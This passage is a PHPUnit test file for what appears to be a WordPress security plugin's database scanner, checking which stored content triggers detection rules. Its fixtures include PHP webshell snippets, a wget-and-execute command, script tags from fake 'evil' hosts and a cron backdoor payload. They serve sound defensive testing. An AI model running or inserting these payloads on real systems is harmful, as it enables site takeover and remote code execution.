<?php

declare(strict_types=1);

namespace ShieldX\Tests;

use PHPUnit\Framework\TestCase;
use ShieldX\Scanner\DatabaseScanner;
use ShieldX\Scanner\ProgressiveDatabaseScanner;

final class DatabaseScannerTest extends TestCase
{
    /** @return array<int,string> */
    private function contentRules(string $kind, string $value): array
    {
        $row = ['options' => ['option_name' => 'widget_text', 'option_value' => $value, 'autoload' => 'yes'],
            'postmeta' => ['meta_id' => 5, 'post_id' => 9, 'meta_key' => '_elementor_data', 'meta_value' => $value],
            'posts' => ['ID' => 7, 'post_content' => $value]][$kind];

        return array_column((new DatabaseScanner(new DatabaseScannerFakeWpdb(), []))->inspectRepairContent($kind, $row), 'rule_id');
    }

    public function testCommonContentAndMixedInjections(): void
    {
        $safe = '<iframe src="https://calendly.com/site"></iframe><link onload="this.onload=null;this.rel=\'stylesheet\'" rel="preload"><script>window.location.href="/thanks";</script>';
        self::assertSame([], $this->contentRules('posts', $safe));
        self::assertSame([], $this->contentRules('posts', '<iframe src="https://loom.com/video?width=1" width="600"></iframe>'));
        $scanner = new DatabaseScanner(new DatabaseScannerFakeWpdb(), [], 'https://example.com:8443/');
        $frame = ['ID' => 7, 'post_content' => '<iframe src="https://example.com:8443/video"></iframe>'];
        self::assertSame([], $scanner->inspectRepairContent('posts', $frame));
        $frame['post_content'] = '<iframe src="https://example.com:8443/caf%C3%A9/video"></iframe>';
        self::assertSame([], $scanner->inspectRepairContent('posts', $frame));
        $frame['post_content'] = '<iframe src="https://example.com:8444/video"></iframe>';
        self::assertNotEmpty($scanner->inspectRepairContent('posts', $frame));
        self::assertContains('SX-DB-SCRIPT-002', $this->contentRules('posts', $safe . '<iframe src="https://loom.com/video" style="opacity:0"></iframe>'));
        foreach (['"//external.example"', '"/" + destination', 'target'] as $expression) {
            self::assertContains('SX-DB-REDIRECT-003', $this->contentRules('posts', $safe . 'window.location=' . $expression . ';'));
        }
    }

    public function testIssue1231OrdinaryTextIsNotCodeButPayloadsStillAre(): void
    {
        foreach (['We use a Content Management System (CMS) here.', 'Heating system (HVAC) repairs', 'The solar system (all eight planets).',
            'Operating system(s); more (text);', 'Our CEO & exec (retired) said', 'Prices start at a system ($500 each)',
            '<script>var m=/id=(\d+)/.exec(location.search);</script>', 'system ("HVAC") repairs',
            serialize([2 => ['title' => 'About', 'text' => 'A Content Management System (CMS) you can edit.']])] as $text) {
            self::assertNotContains('SX-DB-CODE-001', $this->contentRules('options', $text), $text);
            self::assertNotContains('SX-DB-CODE-002', $this->contentRules('postmeta', $text), $text);
        }
        foreach (['<?php system($_GET["c"]);', '<?= exec (id) ?>', 'system($_GET["c"]);', 'system ( $cmd );', 'exec("id");', "exec ('id');", 'exec (\"id\");',
            'system(&quot;id&quot;);', 'system(id);', 'assert($_POST["x"])', 'assert (stripslashes($x));', 'system(chr(105).chr(100));', 'if (system ("id")) {',
            '@eval ($_POST["x"]);', 'eval(x)', 'eval (atob("eA=="))', 'base64_decode("x")', 'base64_decode ("x")', 'gzinflate($x)', 'str_rot13("x")',
            'shell_exec("id")', 'passthru ($x)', 'proc_open($x)', 'popen("id","r")', '$o->exec($_REQUEST["c"])', '"a".system("id")',
            serialize(['code' => 'system($_GET["c"]);'])] as $code) {
            self::assertContains('SX-DB-CODE-001', $this->contentRules('options', $code), $code);
            self::assertContains('SX-DB-CODE-002', $this->contentRules('postmeta', $code), $code);
        }
    }

    public function testIssue1234FramesAndScriptsInsideBuilderJsonAreFound(): void
    {
        foreach (['<iframe src="https://evil.test/pop"></iframe>', '<script src="https://cdn.evil.ru/a.js"></script>', '<iframe src="//evil.test/pop"></iframe>',
            '<script src="//cdn.evil.ru/a.js"></script>'] as $html) {
            self::assertContains('SX-DB-SCRIPT-002', $this->contentRules('posts', $html), $html);
            $tree = [['id' => 'a1', 'elType' => 'widget', 'settings' => ['html' => $html]]];
            $deep = $tree;
            for ($i = 0; $i < 200; ++$i) {
                $deep = [$deep];
            }
            foreach ([json_encode($tree), json_encode($tree, JSON_HEX_TAG | JSON_HEX_QUOT), json_encode(['wrapped' => json_encode($tree)]),
                serialize(['data' => json_encode($tree)]), json_encode($deep, 0, 1024)] as $stored) {
                self::assertContains('SX-DB-SCRIPT-003', $this->contentRules('postmeta', $stored), $stored);
            }
        }
        foreach (['<iframe src="https://www.youtube.com/embed/x"></iframe>', '<iframe src="//www.youtube.com/embed/x"></iframe>', '<p class="a">Text</p>'] as $html) {
            self::assertSame([], $this->contentRules('posts', $html));
            self::assertSame([], $this->contentRules('postmeta', json_encode([['settings' => ['html' => $html]]])));
        }
        $large = json_encode(array_fill(0, 9000, ['settings' => ['html' => '<p class="a">Text "quoted"</p>', 'n' => ['a' => 1]]]));
        $started = microtime(true);
        self::assertSame([], $this->contentRules('postmeta', $large));
        self::assertLessThan(3.0, microtime(true) - $started);
    }

    public function testIssue1231CodeInOtherSpellingsIsFoundAndTextStaysClean(): void
    {
        foreach (['eval ((string)$x);', 'system (/*x*/$a);', 'system ("id" . $x)', 'if(!exec ("id"))die;', 'eval (`id`)', 'system(__DIR__."/x")', 'system(self::$c)', 'system(...$a)',
            '$x=$a.system($c);', 'f().system("id");', 'print(system ("id"));', 'system(trim (  "x" ));', 'if (!system (X)) die;', '$o = exec (X) + 1;', "system (<<<A\nid\nA\n);", '@system (X);'] as $code) {
            self::assertContains('SX-DB-CODE-002', $this->contentRules('postmeta', $code), $code);
        }
        foreach (['var m = re.exec("id")', 'Our exec (string) x', 'The exec ("Chief") said', 'We assert ("claim") that', 'operating system (@home)', 'file system (/etc/passwd)',
            'a system (e.g. "Linux") . Done', 'Management system (CMS) . "Best"', 'the system (std::cout) prints'] as $text) {
            self::assertNotContains('SX-DB-CODE-002', $this->contentRules('postmeta', $text), $text);
        }
    }

    public function testIssue1231SpacedCallsWithShellCharactersInTheCommandAreFound(): void
    {
        foreach (['exec ("wget -q http://e.test/a -O /tmp/a; sh /tmp/a");', 'system ("id > /tmp/x");', 'exec ("sh /tmp/a 2>&1");', "system ('a; b', \$r);", 'system ("echo \\"a\\"; id");',
            'exec (\\"id; w\\");', 'exec (&quot;id; w &lt; x&quot;);', 'exec ("a; b", $o, count($o)) or die;', 'system ("a; b" . "c");'] as $code) {
            self::assertContains('SX-DB-CODE-002', $this->contentRules('postmeta', $code), $code);
        }
        foreach (['system ("HVAC") repairs', 'The exec ("Chief") said', 'Our system ("A; B") is good; see (x);', 'Our system ("A; B") is good (x);', 'The system (&quot;A; B&quot;) is good (&quot;x&quot;);',
            '<script>re.exec ("a;b");</script>', 'The system ("A; B", or so) works.'] as $text) {
            self::assertNotContains('SX-DB-CODE-002', $this->contentRules('postmeta', $text), $text);
        }
        $started = microtime(true);
        $this->contentRules('postmeta', str_repeat('system ("a; b", (', 20000));
        self::assertLessThan(3.0, microtime(true) - $started);
    }

    public function testIssue1234ValuesThatReferToThemselvesDoNotStopTheScan(): void
    {
        $json = '{"h":"<iframe src=\"https:\/\/evil.test\">"}';
        $loop = 'a:2:{i:0;R:1;i:1;s:' . strlen($json) . ':"' . $json . '";}';
        self::assertSame(['SX-DB-SCRIPT-003'], $this->contentRules('postmeta', $loop));
        $safe = '["\"<b>\""]';
        self::assertSame([], $this->contentRules('postmeta', 'a:2:{i:0;R:1;i:1;s:' . strlen($safe) . ':"' . $safe . '";}'));
        $wide = 'a:300:{';
        for ($i = 0; $i < 300; ++$i) {
            $wide .= 'i:' . $i . ';R:4;';
        }
        $cron = 'a:1:{i:5;a:1:{s:3:"foo";a:1:{s:32:"' . md5('x') . '";a:2:{s:4:"code";s:16:"eval($_POST[1]);";s:4:"args";' . $wide . '}}}}}';
        self::assertNotFalse(@unserialize($cron, ['allowed_classes' => false]));
        $row = ['option_name' => 'cron', 'option_value' => $cron, 'autoload' => 'yes'];
        $issues = (new DatabaseScanner(new DatabaseScannerFakeWpdb(), []))->inspectRepairContent('options', $row);
        self::assertContains('SX-DB-CRON-001', array_column($issues, 'rule_id'));
        // Lengths that all point at the same end must not be read again and again.
        $count = 60000;
        $overlap = '';
        for ($i = 1; $i <= $count; ++$i) {
            $overlap .= sprintf('s:%07d:"[', ($count - $i) * 12 + 2);
        }
        $started = microtime(true);
        $this->contentRules('postmeta', $overlap . '\\";');
        self::assertLessThan(3.0, microtime(true) - $started);
    }

    public function testIssue1235AcceptedPluginChangeSaysHowManyNamesAreNotListed(): void
    {
        $db = $this->baselineDatabase();
        $scanner = new DatabaseScanner($db, [4]);
        $scanner->scan();
        $evidence = static function (array $new) use ($db, $scanner): string {
            $db->optionRows[0]['option_value'] = serialize(array_merge(['a/a.php'], $new));

            return $scanner->scanPaths(['db:options:active_plugins'])['issues'][0]['evidence'];
        };
        $text = $evidence(['b/b.php', 'c/c.php']);
        self::assertStringContainsString('2 new: b/b.php, c/c.php;', $text);
        self::assertStringNotContainsString('not listed', $text);
        self::assertStringContainsString('6 new, 1 not listed here', $evidence(['b/b.php', 'c/c.php', 'd/d.php', 'e/e.php', 'f/f.php', 'zz-evil/evil.php']));
        $long = str_repeat('x', 250);
        $text = $evidence([$long . '1/a.php', $long . '2/a.php', 'evil/evil.php']);
        self::assertStringContainsString('3 new, 2 not listed here', $text);
        self::assertStringNotContainsString($long . '2', $text);
        $text = $evidence([$long . $long . '/a.php']);
        self::assertStringContainsString('1 new, 1 not listed here', $text);
        self::assertTrue($scanner->acceptCurrentState('db:options:active_plugins', $text));

        // After an unreadable baseline the whole active list is what gets accepted.
        update_option('shieldx_db_signal_active_plugins', [hash_hmac('sha256', 'a/a.php', 'old key')]);
        update_option('shieldx_db_signal_key_fingerprint', str_repeat('0', 32));
        $db->optionRows[0]['option_value'] = serialize(['a/a.php', 'evil/evil.php']);
        $issue = $scanner->scanPaths(['db:options:active_plugins'])['issues'][0];
        self::assertSame('SX-DB-BASELINE-001', $issue['rule_id']);
        self::assertStringContainsString('2 active: a/a.php, evil/evil.php', $issue['evidence']);
    }

    public function testIssue1238OnlyTheExactTagManagerFallbackFrameIsAllowed(): void
    {
        $frame = '<noscript><iframe src="https://www.googletagmanager.com/ns.html?id=GTM-ABC123" height="0" width="0" style="display:none;visibility:hidden"></iframe></noscript>';
        self::assertSame([], $this->contentRules('options', $frame));
        self::assertSame([], $this->contentRules('options', "<!-- GTM -->\n" . str_replace('><iframe', ">\n<iframe", $frame)));
        foreach ([str_replace('www.googletagmanager.com', 'www.googletagmanager.com.evil.test', $frame),
            str_replace('www.googletagmanager.com', 'evil.test', $frame), str_replace('/ns.html', '/other.html', $frame),
            str_replace('height="0"', 'height="0" onload="x()"', $frame), str_replace(['<noscript>', '</noscript>'], '', $frame),
            str_replace('ns.html?id=GTM-ABC123', 'ns.html?id=GTM-ABC123&url=//evil.test', $frame),
            $frame . '<iframe src="https://evil.test/" width="0"></iframe>', $frame . '<script>eval(atob("x"))</script>'] as $bad) {
            self::assertContains('SX-DB-SCRIPT-001', $this->contentRules('options', $bad), $bad);
        }
    }

    private function baselineDatabase(): DatabaseScannerFakeWpdb
    {
        $db = new DatabaseScannerFakeWpdb();
        $db->adminRows = [['ID' => 4, 'capabilities' => serialize(['custom' => true]), 'user_email' => 'sample@example.test', 'user_login' => 'owner', 'user_pass' => 'first']];
        $db->optionRows = [
            ['option_name' => 'active_plugins', 'option_value' => serialize(['a/a.php'])],
            ['option_name' => 'home', 'option_value' => 'https://public.test'],
            ['option_name' => 'siteurl', 'option_value' => 'https://admin.test'],
        ];

        return $db;
    }

    /** Make the stored records look as if they were written with other security keys. */
    private function simulateKeyChange(): void
    {
        foreach ($GLOBALS['shieldx_test_options'] as $name => $value) {
            if ($name === 'shieldx_db_signal_key_fingerprint') {
                $GLOBALS['shieldx_test_options'][$name] = str_repeat('0', 32);
            } elseif (strpos($name, 'shieldx_db_signal_') === 0) {
                self::assertIsArray($value);
                $value['key'] = str_repeat('0', 32);
                $value['mac'] = array_map(static function (string $digest): string {
                    return strrev($digest);
                }, $value['mac']);
                $GLOBALS['shieldx_test_options'][$name] = $value;
            }
        }
    }

    public function testIssue1235SecurityKeyChangeKeepsUnchangedItemsQuietAndReportsRealChanges(): void
    {
        $db = $this->baselineDatabase();
        $scanner = new DatabaseScanner($db, [4]);
        self::assertSame([], $scanner->scan()['issues']);
        $this->simulateKeyChange();
        self::assertSame([], $scanner->scan()['issues'], 'An unchanged site must not alert after a key change.');
        self::assertSame([], $scanner->scan()['issues']);

        $this->simulateKeyChange();
        $db->adminRows[0]['user_pass'] = 'hijacked';
        $db->optionRows[0]['option_value'] = serialize(['a/a.php', 'evil/evil.php']);
        $db->optionRows[1]['option_value'] = 'https://evil.test';
        foreach ([1, 2] as $round) {
            $issues = array_column($scanner->scan()['issues'], null, 'rule_id');
            $rules = array_keys($issues);
            sort($rules);
            self::assertSame(['SX-DB-PLUGIN-001', 'SX-DB-REDIRECT-002', 'SX-DB-USER-003'], $rules, 'round ' . $round);
            self::assertStringContainsString('evil/evil.php', $issues['SX-DB-PLUGIN-001']['evidence']);
            self::assertStringNotContainsString('a/a.php', $issues['SX-DB-PLUGIN-001']['evidence']);
        }
    }

    public function testIssue1235EarlierBaselinesAreComparedOrNamedForReview(): void
    {
        $legacy = static function (string $value): string {
            return hash_hmac('sha256', $value, wp_salt('auth'));
        };
        $db = $this->baselineDatabase();
        $scanner = new DatabaseScanner($db, [4]);
        add_option('shieldx_db_signal_home', $legacy('https://public.test'));
        add_option('shieldx_db_signal_siteurl', $legacy('https://original.test'));
        $issues = $scanner->scan()['issues'];
        self::assertSame(['SX-DB-REDIRECT-002'], array_column($issues, 'rule_id'));
        self::assertSame('db:options:siteurl', $issues[0]['affected_path']);
        self::assertSame(2, get_option('shieldx_db_signal_home')['v']);

        // This record was never read before the recorded key changed.
        update_option('shieldx_db_signal_home', $legacy('made with an old key'));
        update_option('shieldx_db_signal_key_fingerprint', str_repeat('0', 32));
        foreach ([1, 2] as $round) {
            $issues = array_column($scanner->scan()['issues'], 'rule_id', 'affected_path');
            self::assertSame('SX-DB-BASELINE-001', $issues['db:options:home'], 'round ' . $round);
            self::assertSame('SX-DB-REDIRECT-002', $issues['db:options:siteurl'], 'An open alert must not become a notice.');
        }
        $db->optionRows[1]['option_value'] = 'https://evil.test';
        self::assertSame('SX-DB-REDIRECT-002', array_column($scanner->scan()['issues'], 'rule_id', 'affected_path')['db:options:home']);
    }

    public function testIssue1235AcceptingTheCurrentStateNeedsTheReviewedValue(): void
    {
        $db = $this->baselineDatabase();
        $scanner = new DatabaseScanner($db, [4]);
        $scanner->scan();
        $db->optionRows[1]['option_value'] = 'https://new.test';
        $finding = $scanner->scanPaths(['db:options:home'])['issues'][0];
        $db->optionRows[1]['option_value'] = 'https://evil.test';
        self::assertFalse($scanner->acceptCurrentState('db:options:home', $finding['evidence']));
        self::assertFalse($scanner->acceptCurrentState('db:options:blogname', $finding['evidence']));
        $db->optionRows[1]['option_value'] = 'https://new.test';
        self::assertTrue($scanner->acceptCurrentState('db:options:home', $finding['evidence']));
        self::assertSame([], $scanner->scanPaths(['db:options:home'])['issues']);
        $db->optionRows[1]['option_value'] = 'https://evil.test';
        self::assertSame(['SX-DB-REDIRECT-002'], array_column($scanner->scanPaths(['db:options:home'])['issues'], 'rule_id'));
    }

    /**
     * @runInSeparateProcess
     * @preserveGlobalState disabled
     */
    public function testIssue1235PasswordHashUpgradeIsRecognisedOnlyForTheSamePassword(): void
    {
        if (!function_exists('wp_check_password')) {
            eval('function wp_check_password($password, $hash) { return $hash === "old:" . $password || $hash === "new:" . $password; }');
        }
        if (!function_exists('get_userdata')) {
            eval('function get_userdata($id) { return $GLOBALS["shieldx_1235_user"]; }');
        }
        $db = $this->baselineDatabase();
        $db->adminRows[0]['user_pass'] = 'old:secret';
        $scanner = new DatabaseScanner($db, [4]);
        $scanner->scan();
        $change = static function (string $password, string $old, string $new) use ($db): void {
            $db->adminRows[0]['user_pass'] = $new;
            $GLOBALS['shieldx_1235_user'] = $GLOBALS['shieldx_test_users'][4] = (object) ['ID' => 4, 'user_email' => 'sample@example.test', 'user_pass' => $new];
            DatabaseScanner::recordPasswordRehash($password, 4, (object) ['ID' => 4, 'user_email' => 'sample@example.test', 'user_pass' => $old]);
        };
        $change('secret', 'old:secret', 'new:secret');
        self::assertSame([], $scanner->scan()['issues']);
        $change('other', 'new:secret', 'new:other');
        self::assertSame(['SX-DB-USER-003'], array_column($scanner->scan()['issues'], 'rule_id'));
        // An upgrade of a hash that was never the baseline must not hide the earlier change.
        $change('other', 'old:other', 'new:other');
        self::assertSame(['SX-DB-USER-003'], array_column($scanner->scan()['issues'], 'rule_id'));
    }

    public function testOnlyExactInertLinkTargetsAreExempt(): void
    {
        $scanner = new DatabaseScanner(new DatabaseScannerFakeWpdb(), []);
        $link = '<a href="javascript:void(0)" data-item-key="">Remove</a>';
        $scan = static function (string $html) use ($scanner): array {
            return array_column($scanner->inspectRepairContent('posts', ['ID' => 7, 'post_content' => $html]), 'rule_id');
        };
        self::assertSame([], $scan($link . $link));
        foreach (['<a href="javascript:void(0);other()">', '<img onerror="other()">', '<a href="javascript:other()">'] as $extra) {
            self::assertContains('SX-DB-SCRIPT-002', $scan($link . $extra));
        }
    }

    protected function setUp(): void
    {
        $GLOBALS['shieldx_test_options'] = [
            'wp_user_roles' => [
                'administrator' => ['capabilities' => ['manage_options' => true]],
                'custom' => ['capabilities' => ['edit_users' => true]],
            ],
        ];
    }

    public function testBaselineDetectsCredentialPluginAndIndependentUrlChanges(): void
    {
        $db = new DatabaseScannerFakeWpdb();
        $db->adminRows = [['ID' => 4, 'capabilities' => serialize(['custom' => true]), 'user_email' => 'sample@example.test', 'user_login' => 'owner', 'user_pass' => 'first']];
        $db->optionRows = [
            ['option_name' => 'active_plugins', 'option_value' => serialize([])],
            ['option_name' => 'home', 'option_value' => 'https://public.test'],
            ['option_name' => 'siteurl', 'option_value' => 'https://admin.test'],
        ];
        $scanner = new DatabaseScanner($db, [4]);
        $scanner->scan();
        $db->adminRows[0]['user_pass'] = 'changed';
        $db->optionRows[0]['option_value'] = serialize(['example/example.php']);
        $db->optionRows[2]['option_value'] .= '/changed';
        $ids = array_column($scanner->scan()['issues'], 'rule_id');
        self::assertContains('SX-DB-USER-003', $ids);
        self::assertContains('SX-DB-PLUGIN-001', $ids);
        self::assertContains('SX-DB-REDIRECT-002', $ids);
    }

    public function testDatabaseScannerDetectsStoredThreats(): void
    {
        add_option('shieldx_db_signal_siteurl', hash_hmac('sha256', 'https://original.test', wp_salt('auth')));
        $cron = serialize([
            time() => [
                'evil_backdoor_hook' => [
                    [
                        'args' => [
                            'url' => 'https://evil.test/payload.php',
                            'code' => 'base64_decode("x")',
                        ],
                    ],
                ],
            ],
        ]);
        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->optionRows = [
            ['option_name' => 'widget_text', 'option_value' => '<script>eval(atob("x"))</script>', 'autoload' => 'yes'],
            ['option_name' => 'bloated_cache', 'option_value' => str_repeat('A', 250000), 'autoload' => 'yes'],
            ['option_name' => 'cron', 'option_value' => $cron, 'autoload' => 'yes'],
            ['option_name' => 'siteurl', 'option_value' => 'https://evil.test', 'autoload' => 'yes'],
        ];
        $wpdb->postRows = [
            ['ID' => 7, 'post_type' => 'page', 'post_title' => 'Home', 'post_content' => '<meta http-equiv="refresh" content="0;url=https://evil.test">', 'post_excerpt' => ''],
        ];
        $wpdb->postMetaRows = [
            ['meta_id' => 20, 'post_id' => 7, 'meta_key' => '_builder_data', 'meta_value' => '<script src="https://evil.xyz/gate"></script>'],
        ];
        $wpdb->commentRows = [
            ['comment_ID' => 30, 'comment_post_ID' => 7, 'comment_author' => 'Visitor', 'comment_author_url' => 'https://evil.test/dropper.php', 'comment_content' => 'Nice post'],
        ];
        $wpdb->adminRows = [
            ['ID' => 1, 'user_login' => 'owner', 'user_email' => 'owner@example.com', 'user_registered' => '2026-01-01 00:00:00', 'capabilities' => serialize(['administrator' => true])],
            ['ID' => 2, 'user_login' => 'admin2', 'user_email' => '', 'user_registered' => '2026-06-01 00:00:00', 'capabilities' => serialize(['administrator' => true])],
        ];

        $result = (new DatabaseScanner($wpdb, [1], 'https://example.com/'))->scan();
        $ruleIds = array_column($result['issues'], 'rule_id');

        self::assertGreaterThan(0, $result['items_scanned']);
        self::assertContains('SX-DB-SCRIPT-001', $ruleIds);
        self::assertContains('SX-DB-OPTION-001', $ruleIds);
        self::assertContains('SX-DB-CRON-001', $ruleIds);
        self::assertContains('SX-DB-REDIRECT-002', $ruleIds);
        self::assertContains('SX-DB-REDIRECT-003', $ruleIds);
        self::assertContains('SX-DB-SCRIPT-003', $ruleIds);
        self::assertContains('SX-DB-REDIRECT-005', $ruleIds);
        self::assertContains('SX-DB-USER-001', $ruleIds);
        self::assertContains('SX-DB-USER-002', $ruleIds);
        foreach ($result['issues'] as $issue) {
            self::assertStringNotContainsString('<script>', (string) ($issue['evidence'] ?? ''));
            self::assertStringNotContainsString('base64_decode', (string) ($issue['evidence'] ?? ''));
        }
    }

    public function testIssue1326OneReviewedAdministratorCanBeAccepted(): void
    {
        $GLOBALS['shieldx_test_options'] = ['shieldx_db_admin_baseline' => [1]];
        $wpdb = new DatabaseScannerFakeWpdb();
        foreach ([1 => 'owner', 2 => 'maria', 3 => 'intruder'] as $id => $login) {
            $wpdb->adminRows[] = ['ID' => $id, 'user_login' => $login, 'user_email' => $login . '@example.com', 'user_pass' => 'hash-' . $id, 'user_registered' => '2026-01-01 00:00:00', 'capabilities' => serialize(['administrator' => true])];
        }
        $rules = static function (array $row) use ($wpdb): array {
            $paths = [];
            $inspect = new \ReflectionMethod(DatabaseScanner::class, 'inspectDeepAdministrator');
            if (PHP_VERSION_ID < 80100) {
                $inspect->setAccessible(true);
            }

            return $inspect->invokeArgs(new DatabaseScanner($wpdb), [$row, &$paths]);
        };
        $rules($wpdb->adminRows[0]);
        $finding = $rules($wpdb->adminRows[1])[0];
        self::assertSame('SX-DB-USER-001', $finding['rule_id']);
        self::assertTrue(DatabaseScanner::acceptsCurrentState('SX-DB-USER-001'));
        $scanner = new DatabaseScanner($wpdb);

        $reviewed = $wpdb->adminRows[1];
        self::assertFalse($scanner->acceptCurrentState('db:users:2', 'A finding of the old version has no state tag.'));
        $wpdb->adminRows[1]['user_pass'] = 'changed after the review';
        self::assertFalse($scanner->acceptCurrentState('db:users:2', $finding['evidence']));
        self::assertSame([1], get_option('shieldx_db_admin_baseline'));

        $wpdb->adminRows[1] = $reviewed;
        self::assertTrue($scanner->acceptCurrentState('db:users:2', $finding['evidence']));
        self::assertSame([1, 2], get_option('shieldx_db_admin_baseline'));
        self::assertSame([], $rules($wpdb->adminRows[1]));
        self::assertSame(['SX-DB-USER-001'], array_column($rules($wpdb->adminRows[2]), 'rule_id'), 'Another unknown administrator is still reported.');
        self::assertSame(['SX-DB-USER-003'], array_column($rules(['user_pass' => 'taken over'] + $wpdb->adminRows[1]), 'rule_id'));
    }

    public function testAdminUserEvidenceHashesLoginAndEmail(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->adminRows = [
            ['ID' => 2, 'user_login' => 'admin2', 'user_email' => 'admin2@example.com', 'user_registered' => '2026-06-01 00:00:00', 'capabilities' => serialize(['administrator' => true])],
        ];

        $result = (new DatabaseScanner($wpdb, [1], 'https://example.com/'))->scan();
        $evidence = implode("\n", array_map(static function (array $issue): string {
            return (string) ($issue['evidence'] ?? '');
        }, $result['issues']));

        self::assertStringContainsString('login_sha256=', $evidence);
        self::assertStringContainsString('email_sha256=', $evidence);
        self::assertStringNotContainsString('admin2@example.com', $evidence);
        self::assertStringNotContainsString('login=admin2', $evidence);
    }

    public function testCleanDatabaseRowsDoNotCreateIssues(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->optionRows = [
            ['option_name' => 'siteurl', 'option_value' => 'https://example.com', 'autoload' => 'yes'],
            ['option_name' => 'home', 'option_value' => 'https://example.com', 'autoload' => 'yes'],
            ['option_name' => 'cron', 'option_value' => serialize([time() => ['wp_version_check' => [[]]]]), 'autoload' => 'yes'],
            ['option_name' => 'cron_safe_random', 'option_value' => serialize([time() => ['cron_deadbeefdead' => [['args' => []]]]]), 'autoload' => 'yes'],
        ];
        $wpdb->postRows = [
            ['ID' => 5, 'post_type' => 'post', 'post_title' => 'Hello', 'post_content' => '<p>Hello world</p>', 'post_excerpt' => ''],
        ];
        $wpdb->postMetaRows = [
            ['meta_id' => 11, 'post_id' => 5, 'meta_key' => '_subtitle', 'meta_value' => 'Plain metadata'],
        ];
        $wpdb->commentRows = [
            ['comment_ID' => 12, 'comment_post_ID' => 5, 'comment_author' => 'Reader', 'comment_author_url' => 'https://example.com', 'comment_content' => 'Looks good'],
        ];
        $wpdb->adminRows = [
            ['ID' => 1, 'user_login' => 'owner', 'user_email' => 'owner@example.com', 'user_registered' => '2026-01-01 00:00:00', 'capabilities' => serialize(['administrator' => true])],
        ];

        $result = (new DatabaseScanner($wpdb, [1], 'https://example.com/'))->scan();

        self::assertSame([], $result['issues']);
        self::assertGreaterThanOrEqual(5, $result['items_scanned']);
    }

    public function testTrustedIframeEmbedDoesNotCreateHighScriptFinding(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->postRows = [
            ['ID' => 9, 'post_type' => 'post', 'post_title' => 'Video', 'post_content' => '<iframe src="https://www.youtube.com/embed/abc123"></iframe>', 'post_excerpt' => ''],
        ];

        $result = (new DatabaseScanner($wpdb, [1], 'https://example.com/'))->scan();

        self::assertNotContains('SX-DB-SCRIPT-002', array_column($result['issues'], 'rule_id'));
    }

    public function testScanPathsCanRecheckCronOptionAndItsHooks(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->optionRows = [
            [
                'option_name' => 'cron',
                'option_value' => serialize([
                    1234567890 => [
                        'shieldx_demo_payload_backdoor' => [['args' => ['code' => 'base64_decode("x")']]],
                        'wp_version_check' => [['args' => []]],
                    ],
                ]),
                'autoload' => 'yes',
            ],
        ];

        $result = (new DatabaseScanner($wpdb, [1], 'https://example.com/'))->scanPaths(['db:options:cron']);

        self::assertContains('db:options:cron', $result['inspected_paths']);
        self::assertContains('db:cron:shieldx_demo_payload_backdoor', $result['inspected_paths']);
        self::assertContains('SX-DB-CODE-001', array_column($result['issues'], 'rule_id'));
        self::assertContains('SX-DB-CRON-001', array_column($result['issues'], 'rule_id'));
    }

    public function testCronFindingsIncludeEventSignatureWhenAvailable(): void
    {
        $args = ['code' => 'base64_decode("x")'];
        $signature = md5(serialize($args));
        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->optionRows = [
            [
                'option_name' => 'cron',
                'option_value' => serialize([
                    1234567890 => [
                        'vendor_sync' => [
                            $signature => ['schedule' => 'hourly', 'args' => $args],
                        ],
                    ],
                ]),
                'autoload' => 'yes',
            ],
        ];

        $result = (new DatabaseScanner($wpdb, [1], 'https://example.com/'))->scanPaths(['db:options:cron']);

        self::assertContains('db:cron:vendor_sync', $result['inspected_paths']);
        self::assertContains('db:cron:vendor_sync:' . $signature, $result['inspected_paths']);
        self::assertContains('db:cron:vendor_sync:' . $signature, array_column($result['issues'], 'affected_path'));
    }

    public function testScanPathsDoesNotClaimUninspectedRequestedPath(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();

        $result = (new DatabaseScanner($wpdb, [1], 'https://example.com/'))->scanPaths(['db:options:missing_payload']);

        self::assertSame([], $result['inspected_paths']);
        self::assertSame([], $result['issues']);
    }

    public function testDatabaseScannerDoesNotInstantiateSerializedOptionObjects(): void
    {
        DatabaseScannerWakeupProbe::$wakeups = 0;

        $wpdb = new DatabaseScannerFakeWpdb();
        $wpdb->optionRows = [
            ['option_name' => 'cron', 'option_value' => serialize(new DatabaseScannerWakeupProbe()), 'autoload' => 'yes'],
        ];

        (new DatabaseScanner($wpdb, [1], 'https://example.com/'))->scan();

        self::assertSame(0, DatabaseScannerWakeupProbe::$wakeups);
    }

    public function testOptionScannerUsesIndexFriendlyOptionNamePredicates(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();

        (new DatabaseScanner($wpdb, [1], 'https://example.com/'))->scan();

        self::assertStringNotContainsString("LIKE '%redirect%'", $wpdb->optionSql);
        self::assertStringNotContainsString("LIKE '%insert%'", $wpdb->optionSql);
        self::assertStringNotContainsString('LEFT(option_value, 262144) AS option_value', $wpdb->optionSql);
        self::assertStringContainsString('ORDER BY option_name ASC', $wpdb->optionSql);
        self::assertStringContainsString('LIMIT 250', $wpdb->optionSql);
        self::assertStringContainsString("option_name LIKE 'redirect%'", $wpdb->optionSql);
        self::assertStringContainsString("option_name LIKE 'insert%'", $wpdb->optionSql);
    }

    public function testQuickAndDeepScannersFindPayloadBeyondFormerOptionLimit(): void
    {
        $wpdb = new DatabaseScannerFakeWpdb();
        for ($index = 1; $index <= 850; $index++) {
            $wpdb->optionRows[] = [
                'option_name' => sprintf('deep_option_%04d', $index),
                'option_value' => $index === 850 ? '<script>eval(atob("late"))</script>' : 'clean',
                'autoload' => 'no',
            ];
        }

        $scanner = new DatabaseScanner($wpdb, [1], 'https://example.com/');
        $quick = $scanner->scan();
        self::assertContains('SX-DB-SCRIPT-001', array_column($quick['issues'], 'rule_id'));
        self::assertGreaterThanOrEqual(850, $quick['items_scanned']);

        $engine = new ProgressiveDatabaseScanner($scanner);
        $state = $engine->start();
        $steps = 0;
        while ((string) ($state['status'] ?? '') === 'running' && $steps < 50) {
            $step = $engine->step($state, 125);
            $state = json_decode((string) json_encode($step['state']), true);
            $steps++;
        }

        $result = $engine->result($state);
        self::assertSame('completed', $result['status']);
        self::assertGreaterThanOrEqual(850, $result['items_scanned']);
        self::assertContains('SX-DB-SCRIPT-001', array_column($result['issues'], 'rule_id'));
        self::assertGreaterThan(1, $steps);
